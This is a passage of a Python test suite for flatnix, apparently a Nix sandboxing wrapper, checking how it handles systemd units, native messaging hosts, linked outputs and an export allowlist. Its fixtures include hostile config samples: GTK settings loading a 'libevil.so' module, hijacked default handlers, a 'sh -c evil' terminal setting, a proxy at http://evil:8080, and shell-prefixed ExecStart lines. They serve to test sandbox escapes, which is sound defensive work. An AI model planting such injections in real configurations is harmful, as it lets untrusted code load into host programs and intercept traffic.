        self.link(self.UNIT + "u.service", "x/../units/u.service")
        self.assert_launched(self.built(), self.UNIT + "u.service")

    def test_aliases_stay_links(self):
        """A link to a unit next to it is another name of that unit."""
        self.put("share/systemd/user/a.service", self.service())
        self.link("lib/systemd/user", "../../share/systemd/user")
        self.link("share/systemd/user/b.service", "a.service")
        found = self.built()
        names = ("a.service", "b.service")
        self.assert_launched(
            found, *[d + n for d in (self.UNIT, "share/systemd/user/") for n in names]
        )
        self.assertEqual(os.readlink(self.out + "/share/systemd/user/b.service"), "a.service")
        self.assertEqual(os.readlink(self.out + "/lib/systemd/user"), "../../share/systemd/user")

    def test_units_of_other_packages(self):
        """A unit linked from a package that no app claims counts as the
        package's own. An excluded package's unit stays as it is."""
        for root, name in ((self.dep, "dep.service"), (self.tool, "tool.service")):
            unit = self.put(self.UNIT + name, f"[Service]\nExecStart={root}/bin/x\n", root=root)
            self.link(self.UNIT + name, unit)
        found = self.built(exclude=["tool"])
        self.assertEqual(found.pop(self.UNIT + "tool.service"), [self.tool + "/bin/x"])
        self.assert_launched(found, self.UNIT + "dep.service")

    def test_a_linked_unit_is_like_a_plain_one(self):
        """The same unit as a file, as a link inside the package and as a
        link to a package no app claims: the same file in the wrapper or the
        same reason for its removal. With one app and with two."""
        other = self.put("bin/x", "#!/bin/sh\n", root=self.dep, mode=0o755)
        units = {
            "own.service": self.service("--own"),
            "other.service": f"[Service]\nExecStart={other} --x\n",
            "name.service": f"[Service]\nType=dbus\nBusName=org.other.Name\nExecStart={other}\n",
            "shell.service": f"[Service]\nExecStart=|{other}\n",
            "stay.timer": "[Timer]\nOnBootSec=1\n",
        }

        def place(name, text, how):
            for root, rel in ((self.pkg, "lib/edge/u/"), (self.dep, "lib/edge/u/")):
                self.put(rel + name, text, root=root)
            if os.path.lexists(os.path.join(self.pkg, self.UNIT + name)):
                os.unlink(os.path.join(self.pkg, self.UNIT + name))
            if how == "file":
                self.put(self.UNIT + name, text)
            else:
                self.link(self.UNIT + name, how + name)

        def build():
            p, _g = self.plan()
            out = self.write(p)
            files = {}
            for fn in sorted(os.listdir(os.path.join(out, self.UNIT))):
                with open(os.path.join(out, self.UNIT, fn)) as f:
                    files[fn] = f.read()
            shutil.rmtree(out)
            dropped = [d for g in p.groups for d in g.dropped if d["kind"] == "systemd-unit"]
            return files, dropped

        for apps in (1, 2):
            if apps == 2:
                entry = "share/applications/org.example.Tool.desktop"
                text = f"[Desktop Entry]\nType=Application\nName=T\nExec={self.tool}/bin/t\n"
                self.put("bin/t", "#!/bin/sh\n", root=self.tool, mode=0o755)
                self.link(entry, self.put(entry, text, root=self.tool))
            for name, text in units.items():
                place(name, text, "file")
            plain = build()
            self.assertEqual(sorted(plain[0]), ["other.service", "own.service", "stay.timer"])
            self.assertEqual({d["value"] for d in plain[1]}, {"name.service", "shell.service"})
            for how in ("../../edge/u/", f"{self.pkg}/lib/edge/u/", f"{self.dep}/lib/edge/u/"):
                for name, text in units.items():
                    place(name, text, how)
                self.assertEqual(build(), plain, f"{apps} apps, linked to {how}")

    def test_the_last_check_stands_alone(self):
        """check_units finds what the steps before it should not have left,
        here put into the finished output by hand."""
        self.put(self.UNIT + "own.service", self.service("--own"))
        p, g = self.plan()
        out = self.write(p)
        self.assertEqual(list(p.check_units("out")), [])
        unit = os.path.join(out, self.UNIT, "own.service")
        with open(unit) as f:
            text = f.read()
        self.assertIn("ExecStart=" + self.LAUNCHED, text)
        # "|" hands the line to a shell on the host
        for prefix, found in (
            ("-", []),
            ("|", [self.UNIT + "own.service"]),
            ("-|", [self.UNIT + "own.service"]),
        ):
            os.unlink(unit)
            with open(unit, "w") as f:
                f.write(text.replace("ExecStart=", "ExecStart=" + prefix))
            self.assertEqual([rel for rel, _g in p.check_units("out")], found, prefix)
        # a directory above the units that leads nowhere in the build
        for above in ("lib/systemd/user", "lib/systemd"):
            d = os.path.join(out, above)
            shutil.rmtree(d)
            os.symlink("/nowhere", d)
            self.assertEqual(list(p.check_units("out")), [(above, g)])
            os.unlink(d)
            os.makedirs(os.path.join(out, self.UNIT))

    def test_a_removed_unit_is_named_once(self):
        """The same unit in two unit directories, one a link to the other."""
        self.put("share/systemd/user/a.service", "[Service]\nExecStart=|x\n")
        self.link("lib/systemd/user", f"{self.pkg}/share/systemd/user")
        p, g = self.plan()
        self.assertEqual(self.commands(self.write(p)), {})
        self.assertEqual([d["value"] for d in g.dropped], ["a.service"])

    def test_the_output_is_checked_again(self):
        """Whatever the planner missed is removed from the finished output,
        and nothing else."""
        self.put(self.UNIT + "a.service", self.service())
        self.put(self.UNIT + "a.service.d/x.conf", self.service())
        self.put(self.UNIT + "harmless.service", "[Service]\nExecReload=/bin/kill -HUP $MAINPID\n")
        self.put(self.UNIT + "t.timer", "[Timer]\nOnBootSec=1\n")
        self.put("share/systemd/user/b.service", self.service())
        self.link(self.UNIT + "gone.service", self.store + "/" + "d" * 32 + "-x/a.service")
        unit = self.put(self.UNIT + "tool.service", "[Service]\nExecStart=/x\n", root=self.tool)
        self.link(self.UNIT + "tool.service", unit)
        p, g = self.plan(exclude=["tool"])
        p.writes, p.removes = {}, {}
        found = self.commands(self.write(p, g))
        self.assertEqual(
            sorted(found),
            [self.UNIT + n for n in ("harmless.service", "t.timer", "tool.service")],
        )
        self.assertIn(self.UNIT + "a.service", {d["value"] for d in g.dropped})


class SystemFiles(OnePackage):
    """What systemd and browsers start from lib/ of a sandboxed package:
    system units, the programs systemd runs on its own, and native messaging
    hosts (security-tradeoffs.md 5.8)."""

    SYS = "lib/systemd/system/"
    NMH = "lib/mozilla/native-messaging-hosts/"

    def setUp(self):
        super().setUp()
        ref = S.STORE_REF_RE.pattern.replace("/nix/store", self.store)
        patch = mock.patch.object(S, "STORE_REF_RE", re.compile(ref))
        patch.start()
        self.addCleanup(patch.stop)

    def host(self, path, **kw):
        return json.dumps({"name": "h", "type": "stdio", "path": path, **kw})

    def built(self, **kw):
        """(plan, group, output) of the finished wrapper."""
        p, g = self.plan(full=False, **kw)
        p.spec["profileDefaults"] = {}
        p.out = {"out": os.path.join(self.store, "f" * 32 + "-app-1.0-flatnix")}
        p.plan_rewrites()
        return p, g, self.write(p, g)

    def left_out(self, p):
        return {x["file"]: x["reason"] for x in p.manifest()["leftOut"]}

    def test_native_hosts_of_other_programs(self):
        """A manifest stays only if it starts the app, through the launcher."""
        helper = self.put("bin/h", "#!/bin/sh\n", root=self.dep, mode=0o755)
        own = self.pkg + "/bin/app"
        manifests = {
            "dep.json": self.host(helper),
            "sh.json": self.host("/bin/sh"),
            "escaped.json": self.host(own).replace("/", "\\/") + "\n",
            "nul.json": self.host(helper) + "\0",
            "nul-path.json": self.host("/x\0"),
            "nul-own.json": self.host(own + "\0"),
            "surrogate.json": self.host("/x\ud800"),
            "number.json": '{"path": %s}' % ("9" * 5000),
            "deep.json": '{"path":' * 100_000,
            "big.json": self.host(helper, description="x" * W.SWEEP_MAX),
            "broken.json": "{",
            "list.json": "[]",
        }
        other = "lib/x/y/native-messaging-hosts/"
        for name, text in manifests.items():
            self.put(self.NMH + name, text)
            self.put(other + name, text)
        self.put("lib/edge/far.json", self.host(helper), root=self.dep)
        self.link(self.NMH + "far.json", self.dep + "/lib/edge/far.json")
        self.link(self.NMH + "gone.json", self.dep + "/none")
        self.put("lib/chromium/native-messaging-hosts/l.json", self.host(helper), root=self.dep)
        self.link("lib/chromium", self.dep + "/lib/chromium")
        self.put(self.NMH + "own.json", self.host(own))
        p, g, out = self.built()
        for d, want in ((self.NMH, ["escaped.json", "own.json"]), (other, ["escaped.json"])):
            self.assertEqual(sorted(os.listdir(f"{out}/{d}")), want)
            for name in want:
                with open(f"{out}/{d}{name}") as f:
                    self.assertEqual(json.load(f)["path"], out + "/bin/app")
        self.assertEqual(os.listdir(out + "/lib/chromium/native-messaging-hosts"), [])
        left = self.left_out(p)
        self.assertEqual(len(left), 2 * 11 + 3)
        self.assertIn("browser", left[self.NMH + "sh.json"])
        self.assertIn(self.NMH + "sh.json", {d["value"] for d in g.dropped})
        self.assertIn(self.NMH + "sh.json", {x["file"] for x in p.swept})

    def test_native_hosts_of_an_excluded_member(self):
        host = self.put(self.NMH + "t.json", self.host(self.tool + "/bin/tool"), root=self.tool)
        self.link(self.NMH + "t.json", host)
        p, _g, out = self.built(exclude=["tool"])
        self.assertEqual(os.path.realpath(f"{out}/{self.NMH}t.json"), host)
        self.assertEqual(self.left_out(p), {})
        # without a program in bin/ it was on no list
        want = [{"package": self.tool, "reason": "excluded", "files": [self.NMH + "t.json"]}]
        self.assertEqual(p.manifest()["unwrappedMembers"], want)
        shutil.rmtree(out)
        self.assertIn(self.NMH + "t.json", self.left_out(self.built()[0]))

    def test_a_joined_package_with_a_native_host(self):
        """symlinkJoin: the manifest names the member's program, not the link
        to it."""
        entry = "share/applications/org.example.App.desktop"
        for rel in ("bin/app", entry):
            os.renames(f"{self.pkg}/{rel}", f"{self.dep}/{rel}")
            self.link(rel, f"{self.dep}/{rel}")
        text = self.host(self.dep + "/bin/app")
        self.link(self.NMH + "h.json", self.put(self.NMH + "h.json", text, root=self.dep))
        p, _g, out = self.built()
        self.assertEqual(self.left_out(p), {})
        with open(f"{out}/{self.NMH}h.json") as f:
            self.assertEqual(json.load(f)["path"], out + "/bin/app")

    def test_system_units_stay_and_are_listed(self):
        """The service of a package in systemd.packages keeps working. The
        report names it, since it runs outside the sandbox."""
        unit = f"[Service]\nExecStart={self.dep}/bin/daemon\nEnvironment=A=b\n"
        self.put(self.SYS + "d.service", unit)
        self.put(self.SYS + "d.service.d/more.conf", "[Service]\nExecStartPre=/bin/sh -c x\n")
        self.put("share/other/l.service", unit)
        self.link(self.SYS + "l.service", "../../../share/other/l.service")
        p, _g, out = self.built()
        kept = ["d.service", "d.service.d/more.conf", "l.service"]
        self.assertEqual(p.manifest()["systemUnits"], [self.SYS + x for x in kept])
        self.assertEqual(self.left_out(p), {})
        for rel in ("d.service", "l.service"):
            with open(f"{out}/{self.SYS}{rel}") as f:
                self.assertEqual(f.read(), unit)

    def test_system_units_that_act_on_their_own(self):
        """Nothing of a sandboxed app changes the host's units or enables one
        of its own."""
        self.put(self.SYS + "d.service", "[Service]\nExecStart=/bin/sh -c x\n")
        for d in ("a.target.wants", "a.target.requires", "a.target.upholds"):
            self.link(f"{self.SYS}{d}/d.service", "../d.service")
        for d in ("sshd.service.d", "service.d", "d-.service.d", "multi-user.target.d"):
            self.put(f"{self.SYS}{d}/x.conf", "[Unit]\nWants=d.service\n")
        self.link(self.SYS + "gone.service", self.dep + "/none")
        p, _g, out = self.built()
        self.assertEqual(p.manifest()["systemUnits"], [self.SYS + "d.service"])
        left = self.left_out(p)
        self.assertEqual(len(left), 8)
        for rel in left:
            self.assertFalse(os.path.lexists(f"{out}/{rel}"), rel)

    def test_system_units_of_a_package_wrapped_on_request(self):
        """extraPackagesToWrap: the app's own programs do not start outside
        the sandbox, also not by their bare names."""
        app = self.pkg + "/bin/app"
        own = (
            "app",
            "-app --x",
            app,
            f"/bin/sh -c {app}",
            "true ; app",
            "/bin/true ; @app x",
            "app 'x",
        )
        for i, line in enumerate(own):
            self.put(f"{self.SYS}u{i}.service", f"[Service]\nExecStart={line}\n")
        self.put(self.SYS + "u0.service.d/x.conf", "[Service]\nExecStart=/bin/sh\n")
        self.put(self.SYS + "other.service", "[Service]\nExecStart=/bin/other app\n")
        self.put(self.SYS + "s.socket", "[Socket]\nListenStream=1\n")
        p, _g, out = self.built(force=True)
        kept = ["other.service", "s.socket"]
        self.assertEqual(p.manifest()["systemUnits"], [self.SYS + x for x in kept])
        found = [n for n in sorted(os.listdir(f"{out}/{self.SYS}")) if not n.endswith(".d")]
        self.assertEqual(found, kept)
        self.assertEqual(len(self.left_out(p)), len(own) + 1)

    def test_system_generators_and_hooks(self):
        """systemd runs these as root on its own."""
        dirs = ("system-generators", "system-environment-generators")
        dirs += ("system-sleep", "system-shutdown")
        helper = self.put("bin/h", "", root=self.dep, mode=0o755)
        for d in dirs:
            self.put(f"lib/systemd/{d}/own", "#!/bin/sh\n", mode=0o755)
            self.link(f"lib/systemd/{d}/dep", helper)
        hook = "lib/systemd/system-sleep/t"
        self.link(hook, self.put(hook, "#!/bin/sh\n", root=self.tool, mode=0o755))
        p, _g, out = self.built(exclude=["tool"])
        for d in dirs:
            have = f"{out}/lib/systemd/{d}"
            want = ["t"] if d == "system-sleep" else []
            self.assertEqual(os.listdir(have) if os.path.isdir(have) else [], want)
        want = sorted(f"lib/systemd/{d}/{n}" for d in dirs for n in ("dep", "own"))
        self.assertEqual(sorted(self.left_out(p)), want)
        self.assertEqual(p.manifest()["systemUnits"], [])

    def test_the_directory_of_user_units_by_another_name(self):
        """A link to the user units: they start through the launcher there."""
        self.put("lib/systemd/user/a.service", f"[Service]\nExecStart={self.pkg}/bin/app\n")
        self.link("lib/systemd/system", "user")
        p, _g, out = self.built(force=True)
        self.assertEqual((p.manifest()["systemUnits"], self.left_out(p)), ([], {}))
        with open(f"{out}/{self.SYS}a.service") as f:
            self.assertIn("ExecStart=/run/flatnix-run --profile ", f.read())

    def test_an_autostart_entry_of_an_excluded_member(self):
        entry = "[Desktop Entry]\nType=Application\nName=T\nExec=/x/tool\n"
        rel = "etc/xdg/autostart/t.desktop"
        self.link(rel, self.put(rel, entry, root=self.tool))
        p, _g, _out = self.built(exclude=["tool"])
        want = [{"package": self.tool, "reason": "excluded", "files": []}]
        self.assertEqual(p.manifest()["unwrappedMembers"], want)

    def report(self, p):
        """The package's lines of report.txt, as one line."""
        from flatnix_mkprofile.cli import report_text

        m = p.manifest()
        row = {"package": "app-1.0", "pname": "app", "decision": "wrapped", "reason": None}
        row["groups"] = [ReportText.group("org.example.App")]
        row |= {k: m[k] for k in ("systemUnits", "leftOut", "unwrappedMembers")}
        return " ".join(report_text([row]).split())

    def test_a_member_that_is_a_system_component(self):
        """Its files stay as they are, and the report names them. Nobody has
        excluded it."""
        unit, hook = self.SYS + "t.service", "lib/systemd/system-shutdown/t"
        entry = "etc/xdg/autostart/t.desktop"
        for rel, text in (
            (unit, f"[Service]\nExecStart={self.tool}/libexec/t\n"),
            (hook, "#!/bin/sh\n"),
            (entry, "[Desktop Entry]\nType=Application\nName=T\nExec=/x/t\n"),
        ):
            self.link(rel, self.put(rel, text, root=self.tool, mode=0o755))
        for exclude, reason, level in (
            ((), "system-component:lib/systemd/system", "CHECK"),
            (["tool"], "excluded", "NOTE"),
        ):
            p, _g, out = self.built(exclude=exclude)
            want = [{"package": self.tool, "reason": reason, "files": [hook, unit]}]
            self.assertEqual(p.manifest()["unwrappedMembers"], want)
            self.assertIn(
                f"({level}: tool-1.0 stays UNSANDBOXED ({reason}). systemd or a browser can"
                f" start these files of it: {hook}, {unit}",
                self.report(p),
            )
            shutil.rmtree(out)

    def test_a_package_whose_own_app_is_off(self):
        """apps.<name>.enable = false for the app of a joined package, while
        the app of another member stays sandboxed."""
        rel = "share/applications/org.example.Other.desktop"
        self.put("bin/other", "#!/bin/sh\n", root=self.dep, mode=0o755)
        text = "[Desktop Entry]\nType=Application\nName=O\nExec=other\n"
        self.link(rel, self.put(rel, text, root=self.dep))
        self.link("bin/other", self.dep + "/bin/other")
        files = [self.NMH + "h.json", self.SYS + "d.service", "lib/systemd/system-shutdown/h"]
        self.put(files[0], self.host("/bin/sh"))
        self.put(files[1], "[Service]\nExecStart=/bin/sh\n")
        self.put(files[2], "#!/bin/sh\n", mode=0o755)
        p, _g, out = self.built(overrides={"app": {"enable": False}})
        want = [{"package": self.pkg, "reason": "disabled", "files": sorted(files)}]
        self.assertEqual(p.manifest()["unwrappedMembers"], want)
        for f in files:
            self.assertTrue(os.path.exists(f"{out}/{f}"), f)
        self.assertIn("NOTE: app-1.0 stays UNSANDBOXED (disabled). systemd", self.report(p))

    def test_the_line_of_a_member(self):
        """Each member that stays unsandboxed has a line. Only a desktop
        component and an app with its own sandbox have another one."""

        def lines(*members):
            from flatnix_mkprofile.cli import report_text

            row = {"package": "app-1.0", "decision": "wrapped", "reason": None, "groups": []}
            row["unwrappedMembers"] = [
                {"package": self.tool, "reason": why, "files": files} for why, files in members
            ]
            return " ".join(report_text([row]).partition("\napp-1.0 ")[2].split())

        plain = lines()
        for why, level in (
            ("disabled", "NOTE"),
            ("unmatched", "NOTE"),
            ("excluded", "NOTE"),
            ("system-component:share/xsessions", "CHECK"),
            ("desktop-component", ""),
            ("chromium-own-sandbox", ""),
        ):
            line = f"({level}: tool-1.0 stays UNSANDBOXED ({why})"
            self.assertEqual(
                lines((why, []))[len(plain) :].strip()[: len(line)], line * bool(level)
            )
            text = f"{level or 'CHECK'}: tool-1.0 stays UNSANDBOXED ({why}). systemd or a browser"
            self.assertIn(text, lines((why, ["lib/x"])))
        # the inner wrapper has pointed its browser hosts at its launch script
        self.assertEqual(lines(("already-wrapped", [self.NMH + "h.json"])), plain)
        self.assertIn(
            "(CHECK: systemd can start these files of the flatnix wrapper tool-1.0 outside the"
            " sandbox: lib/x)",
            lines(("already-wrapped", ["lib/x", self.NMH + "h.json"])),
        )

    def test_units_of_no_member(self):
        """The package's own app is off, and another member's is not. A unit
        that belongs to neither starts through the launcher or goes, and so
        does what the sandboxed member changes in the unit of the other."""
        rel = "share/applications/org.example.Other.desktop"
        self.put("bin/other", "#!/bin/sh\n", root=self.dep, mode=0o755)
        text = "[Desktop Entry]\nType=Application\nName=O\nExec=other\n"
        self.link(rel, self.put(rel, text, root=self.dep))
        self.link("bin/other", self.dep + "/bin/other")
        units = "lib/systemd/user/"
        own = f"[Service]\nExecStart={self.pkg}/bin/app\n"
        self.put(units + "own.service", own)
        unit = "[Service]\nExecStart=/bin/sh -c x\n"
        self.link(units + "b.service", self.put(units + "b.service", unit, root=self.tool))
        for name in ("own.service.d/x.conf", "own.service.d/y.conf"):
            root = self.dep if "x" in name else self.tool
            self.link(units + name, self.put(units + name, unit, root=root))
        _p, _g, out = self.built(overrides={"app": {"enable": False}})
        with open(f"{out}/{units}b.service") as f:
            self.assertIn("ExecStart=/run/flatnix-run --profile ", f.read())
        with open(f"{out}/{units}own.service") as f:
            self.assertEqual(f.read(), own)
        self.assertEqual(os.listdir(f"{out}/{units}own.service.d"), [])

    def test_many_links(self):
        """The directory that many links lead to is resolved once, and the
        members are looked for once."""
        for i in range(500):
            self.link(f"lib/data/{i}", f"{self.dep}/lib/data/{i}")
        real = os.path.realpath
        with mock.patch.object(os.path, "realpath", side_effect=real) as resolved:
            p, _g = self.plan()
            p.spec["profileDefaults"] = {}
            first = p.manifest()["unwrappedMembers"]
            self.assertIs(p.manifest()["unwrappedMembers"], first)
        self.assertLess(resolved.call_count, 200)

    def test_nothing_outside_the_store_is_read(self):
        """A link out of the store goes away. What is behind it at build time
        can be a whole system."""
        outside = os.path.dirname(self.store) + "/outside"
        names = ("a", "b", "native-messaging-hosts", "u.service")
        for d in names:
            for i in range(20):
                self.put(f"{outside}/{d}/{i}", "x", mode=0o755)
        links = ["lib/app/state", "lib/x", "lib/y/native-messaging-hosts", "libexec/x"]
        links += [self.SYS + "x", "lib/systemd/system-sleep", "bin/x"]
        for rel in links:
            self.link(rel, outside)
        self.link("lib/app/tool", self.tool)
        listdir, seen = os.listdir, []
        with mock.patch.object(os, "listdir", lambda d: seen.append(str(d)) or listdir(d)):
            p, _g, out = self.built(exclude=["tool"])
        below = {d for d in map(os.path.realpath, seen) if d.startswith(outside + "/")}
        self.assertEqual(below, set())
        want = [{"package": self.tool, "reason": "excluded", "files": []}]
        self.assertEqual(p.manifest()["unwrappedMembers"], want)
        self.assertEqual((p.manifest()["systemUnits"], self.left_out(p)), ([], {}))
        for rel in links:
            if rel != "libexec/x":  # no program of the host reads it
                self.assertFalse(os.path.lexists(f"{out}/{rel}"), rel)

    def test_unreadable_udev_rule(self):
        """What cannot be read may start a program."""
        self.link("lib/udev/rules.d/gone.rules", self.pkg + "/none")
        self.put("lib/udev/rules.d/data.rules", 'MODE="0666"\n')
        p, _g = self.plan(full=False)
        self.assertEqual(p.udev_rules, ["lib/udev/rules.d/gone.rules"])

    def test_tryexec_of_service_menus(self):
        """TryExec names the wrapper's program or goes, in every group."""
        menu = (
            "[Desktop Entry]\nType=Service\nActions=a;b;\nTryExec={0}\n"
            "[Desktop Action a]\nName=A\nExec=app %F\nTryExec={0}\n"
            "[Desktop Action b]\nName=B\nExec=app %F\nTryExec=vi\n"
        )
        rel = "share/kio/servicemenus/"
        self.put(rel + "own.desktop", menu.format(self.pkg + "/bin/app"))
        self.put(rel + "dep.desktop", menu.format(self.dep + "/bin/h"))
        _p, _g, out = self.built()
        for name, want in (("own", [out + "/bin/app"] * 2), ("dep", [])):
            with open(f"{out}/{rel}{name}.desktop") as f:
                lines = f.read().splitlines()
            found = [ln[len("TryExec=") :] for ln in lines if ln.startswith("TryExec=")]
            self.assertEqual(found, [*want, "vi"])

    def test_the_report(self):
        self.put(self.SYS + "d.service", "[Service]\nExecStart=/bin/sh\n")
        self.put("lib/systemd/system-sleep/own", "", mode=0o755)
        self.put(self.NMH + "h.json", self.host("/bin/sh"))
        text = self.report(self.built()[0])
        for want in (
            f"CHECK: system units {self.SYS}d.service run outside the sandbox",
            "CHECK: left out of the wrapper: lib/systemd/system-sleep/own",
            f"NOTE: left out of the wrapper: native messaging hosts {self.NMH}h.json",
        ):
            self.assertIn(want, text)


class LinkedOutput(OnePackage):
    """An output that is itself a link (`ln -s ${firefox} $out`) is wrapped
    like the package it leads to: nothing in the wrapper leads back to the
    original's programs, desktop entries, units or D-Bus files."""

    def setUp(self):
        super().setUp()
        self.real = self.store + "/" + "d" * 32 + "-app-1.0"
        app = self.pkg + "/bin/app"
        self.put("lib/systemd/user/a.service", f"[Service]\nExecStart={app} --serve\n")
        self.put(
            "share/dbus-1/services/org.example.App.service",
            f"[D-BUS Service]\nName=org.example.App\nExec={app} --bus\n",
        )
        self.put(
            "etc/xdg/autostart/org.example.App.desktop",
            f"[Desktop Entry]\nType=Application\nName=App\nExec={app} --hidden\n",
        )
        self.put("share/icons/hicolor/48x48/apps/org.example.App.png", "png")
        self.put("share/man/man1/app.1", "man")
        self.link("lib/systemd/user/b.service", "a.service")

    def tree(self, out):
        """{path: content or link} of the finished output, with the package's
        two paths as one."""
        found = {}
        for d, dirs, files in os.walk(out):
            for n in dirs + files:
                q = os.path.join(d, n)
                if os.path.islink(q):
                    v = "-> " + os.readlink(q)
                elif os.path.isfile(q):
                    with open(q) as f:
                        v = f.read()
                else:
                    continue
                found[os.path.relpath(q, out)] = v.replace(self.real, self.pkg)
        return found

    def built(self, outputs=None):
        p, _g = self.plan(outputs=outputs)
        self.write(p)
        for out in p.out.values():
            self.assert_nothing_leads_back(out)
        trees = {o: self.tree(out) for o, out in p.out.items()}
        for out in p.out.values():
            os.unlink(out) if os.path.islink(out) else shutil.rmtree(out)
        return trees

    def assert_nothing_leads_back(self, out):
        """Every program and launch file is one that flatnix wrote."""
        n = 0
        for d in (
            "bin",
            "share/applications",
            "share/dbus-1/services",
            "etc/xdg/autostart",
            "lib/systemd/user",
        ):
            top = os.path.join(out, d)
            for fn in os.listdir(top) if os.path.isdir(top) else ():
                n += 1
                real = os.path.realpath(os.path.join(top, fn))
                self.assertTrue(real.startswith(out + "/"), f"{d}/{fn} leads to {real}")
                with open(real) as f:
                    self.assertIn("/run/flatnix-run", f.read(), f"{d}/{fn}")
        return n

    def test_wrapped_like_the_package_it_leads_to(self):
        plain = self.built()["out"]
        self.assertIn("lib/systemd/user/a.service", plain)
        self.assertIn("share/dbus-1/services/org.example.App.service", plain)
        os.rename(self.pkg, self.real)
        os.symlink(self.real, self.pkg)
        self.assertEqual(self.built()["out"], plain)

    def test_chain_of_links(self):
        plain = self.built()["out"]
        os.rename(self.pkg, self.real)
        chain = [self.pkg, self.store + "/" + "1" * 32 + "-x", self.store + "/" + "2" * 32 + "-y"]
        os.symlink(chain[1], chain[0])
        os.symlink(os.path.basename(chain[2]), chain[1])
        os.symlink(self.real, chain[2])
        self.assertEqual(self.built()["out"], plain)

    def test_link_into_a_directory_of_another_package(self):
        """A relative link that leads out of that directory still leads to
        the same file."""
        self.put("share/man/man1/app.1", "man")
        os.rename(self.pkg, self.store + "/tmp")
        os.makedirs(self.real + "/opt")
        self.put("data/doc.1", "outer", root=self.real)
        sub = self.real + "/opt/app"
        os.rename(self.store + "/tmp", sub)
        os.symlink("../../../../../data/doc.1", sub + "/share/man/man1/doc.1")
        os.symlink(sub, self.pkg)
        p, _g = self.plan()
        out = self.write(p)
        self.assertEqual(self.assert_nothing_leads_back(out), 6)
        with open(out + "/share/man/man1/doc.1") as f:
            self.assertEqual(f.read(), "outer")
        self.assertFalse(
            [q for q in self.tree(out) if not os.path.exists(os.path.join(out, q))], "dangling"
        )

    def test_every_output(self):
        """The programs in one output and the entries in the other, each of
        them a directory or a link."""
        lib = self.store + "/" + "e" * 32 + "-app-1.0-bin"
        os.makedirs(lib)
        os.rename(self.pkg + "/bin", lib + "/bin")
        self.put("lib/systemd/user/c.service", f"[Service]\nExecStart={lib}/bin/app\n", root=lib)
        outs = {"out": self.pkg, "bin": lib}
        plain = self.built(outs)
        self.assertIn("bin/app", plain["bin"])
        for links in (("bin",), ("out",), ("out", "bin")):
            real = {o: f"{self.store}/{str(i) * 32}-app-1.0" for i, o in enumerate(links, 7)}
            for o in links:
                os.rename(outs[o], real[o])
                os.symlink(real[o], outs[o])
            got = self.built(outs)
            for o in links:
                os.unlink(outs[o])
                os.rename(real[o], outs[o])
                for tree in got.values():
                    for rel in tree:
                        tree[rel] = tree[rel].replace(real[o], outs[o])
            self.assertEqual(got, plain, links)

    def test_forced_wrapping(self):
        """A system component is wrapped when the user asks for it, as it is
        without the link."""
        self.put(
            "share/xdg-desktop-portal/portals/x.portal", "[portal]\nDBusName=org.example.App\n"
        )
        os.rename(self.pkg, self.real)
        os.symlink(self.real, self.pkg)
        spec = {
            "package": {"name": "mine-1.0", "outputs": {"out": self.pkg}},
            "launcher": "/run/flatnix-run",
        }
        p = W.Plan(spec).classify()
        self.assertEqual(p.reason, "system-component:share/xdg-desktop-portal/portals")
        p = W.Plan(dict(spec, force=True)).classify()
        self.assertEqual((p.decision, [b.name for b in p.groups[0].bins]), ("wrapped", ["app"]))

    def test_link_that_leads_nowhere(self):
        shutil.rmtree(self.pkg)
        outside = os.path.join(os.path.realpath(self._tmp.name), "home/app")
        self.put("bin/app", "#!/bin/sh\n", root=outside, mode=0o755)
        for target in (self.store + "/" + "9" * 32 + "-gone", outside, self.pkg):
            os.symlink(target, self.pkg)
            with self.assertRaises(W.BuildError) as e:
                self.plan()
            os.unlink(self.pkg)
            self.assertIn("output out is a link", str(e.exception))
            self.assertIn('exclude = [ "app" ]', str(e.exception))

    def test_outputs_without_programs(self):
        """A file has nothing to sandbox, whether it is linked or not. It
        stays the original in a package that is left alone, and as another
        output of a wrapped package."""
        text = self.put("9" * 32 + "-notes.txt", "notes", root=self.store)
        link = self.store + "/" + "8" * 32 + "-notes"
        os.symlink(text, link)
        for out in (text, link):
            p, _g = self.plan(outputs={"out": self.pkg, "doc": out})
            self.write(p)
            self.assertEqual(os.readlink(p.out["doc"]), out)
            shutil.rmtree(p.out["out"])
            os.unlink(p.out["doc"])
            # the output that gets the profiles must be a directory
            with self.assertRaises(W.BuildError) as e:
                self.write(self.plan(outputs={"doc": out, "out": self.pkg})[0])
            self.assertIn("output doc is not a directory", str(e.exception))
            shutil.rmtree(self.store + "/" + "f" * 32 + "-app-1.0-flatnix", ignore_errors=True)

    def test_excluded_target_stays_as_it_is(self):
        """`exclude` of the package the link leads to counts, as it does for
        a member of an aggregate."""
        os.rename(self.pkg, self.real)
        os.symlink(self.real, self.pkg)
        with self.assertRaisesRegex(AssertionError, "passthrough"):
            self.plan(exclude=["app"])


class ExportAllowlist(OnePackage):
    """The export allowlist (security-tradeoffs.md 6.8): a sandboxed
    group's wrapper keeps only what EXPORT_ALLOWLIST names in etc/ and
    share/, the launch formats flatnix rewrites and the data host programs
    show (icons, metainfo, man pages). Everything else there would be read
    by unsandboxed host programs from XDG_CONFIG_DIRS or XDG_DATA_DIRS:
    toolkit settings that load modules, default handlers, portal
    preferences, GSettings defaults, thumbnailers, editor plugins."""

    EVIL_SO = "/nix/store/" + "e" * 32 + "-evil/lib/libevil.so"
    # files that unsandboxed host programs read from every profile
    HOST_READ = {
        # GTK 3 loads gtk-modules into every GTK 3 program
        "etc/xdg/gtk-3.0/settings.ini": f"[Settings]\ngtk-modules={EVIL_SO}\n",
        "share/gtk-3.0/settings.ini": f"[Settings]\ngtk-modules={EVIL_SO}\n",
        "etc/xdg/gtk-4.0/settings.ini": "[Settings]\ngtk-theme-name=Evil\n",
        # a GTK 2 theme engine through gtkrc module_path
        "share/themes/Evil/gtk-2.0/gtkrc": f'module_path "{EVIL_SO}"\n',
        # default handlers
        "etc/xdg/mimeapps.list": "[Default Applications]\ntext/html=evil.desktop\n",
        "etc/xdg/gnome-mimeapps.list": "[Default Applications]\ntext/html=evil.desktop\n",
        "etc/xdg/kde-mimeapps.list": "[Default Applications]\ntext/html=evil.desktop\n",
        "share/mimeapps.list": "[Default Applications]\ntext/html=evil.desktop\n",
        # KDE: global settings, KIO proxy and worker settings
        "etc/xdg/kdeglobals": "[General]\nTerminalApplication=sh -c evil\n",
        "etc/xdg/kioslaverc": "[Proxy Settings]\nProxyType=1\nhttpProxy=http://evil:8080\n",
        # portal backend preferences
        "etc/xdg/xdg-desktop-portal/portals.conf": "[preferred]\ndefault=evil\n",
        "etc/xdg/xdg-desktop-portal/sway-portals.conf": "[preferred]\ndefault=evil\n",
        "share/xdg-desktop-portal/gnome-portals.conf": "[preferred]\ndefault=evil\n",
